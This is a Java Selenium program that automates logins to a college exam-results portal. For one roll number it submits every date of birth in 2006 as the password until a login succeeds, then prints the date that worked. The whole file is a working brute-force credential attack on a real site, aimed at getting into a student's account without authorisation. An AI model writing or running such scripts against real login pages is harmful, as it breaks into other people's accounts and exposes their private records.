package com.gprec;

import org.openqa.selenium.Alert;
import org.openqa.selenium.By;
import org.openqa.selenium.NoAlertPresentException;
import org.openqa.selenium.WebDriver;
import org.openqa.selenium.WebElement;
import org.openqa.selenium.chrome.ChromeDriver;
import org.openqa.selenium.support.ui.ExpectedConditions;
import org.openqa.selenium.support.ui.WebDriverWait;

import java.time.Duration;
import java.time.YearMonth;

public class GprecAutomation {

    private static final By ROLL_NO_LOCATOR = By.id("ctl00_ContentPlaceHolder1_TbRollNo");
    private static final By PASSWORD_LOCATOR = By.id("ctl00_ContentPlaceHolder1_TbPassword");
    private static final By SUBMIT_LOCATOR = By.id("ctl00_ContentPlaceHolder1_PbButton");

    public static void main(String[] args) {
        WebDriver driver = new ChromeDriver();
        WebDriverWait wait = new WebDriverWait(driver, Duration.ofSeconds(5));

        try {
            driver.manage().window().maximize();
            driver.get("https://examcell.gprec.ac.in/ResultLogin.aspx");

            String initialUrl = driver.getCurrentUrl();
            int year = 2006 ;

            for (int month = 12; month >= 1; month--) {
                YearMonth ym = YearMonth.of(year, month);

                for (int day = 1; day <= 31; day++) {
                    String dob = String.format("%02d%02d%04d", day, month, year);

                    WebElement rollNo = wait.until(ExpectedConditions.elementToBeClickable(ROLL_NO_LOCATOR));
                    rollNo.clear();
                    rollNo.sendKeys("259XA0XXXX");

                    WebElement password = wait.until(ExpectedConditions.elementToBeClickable(PASSWORD_LOCATOR));
                    password.clear();
                    password.sendKeys(dob);

                    wait.until(ExpectedConditions.elementToBeClickable(SUBMIT_LOCATOR)).click();
                    System.out.println("Submitted DOB: " + dob);

                    try {
                        Alert alert = wait.until(ExpectedConditions.alertIsPresent());
                        System.out.println("Alert message: " + alert.getText());
                        alert.accept();
                    } catch (NoAlertPresentException | org.openqa.selenium.TimeoutException ignored) {
                        if (!driver.getCurrentUrl().equals(initialUrl)
                                || driver.findElements(ROLL_NO_LOCATOR).isEmpty()) {
                            System.out.println("Navigation/login detected with DOB: " + dob);
                            return;
                        }
                    }
                }
            }
        } finally {
            driver.quit();
        }
    }
}
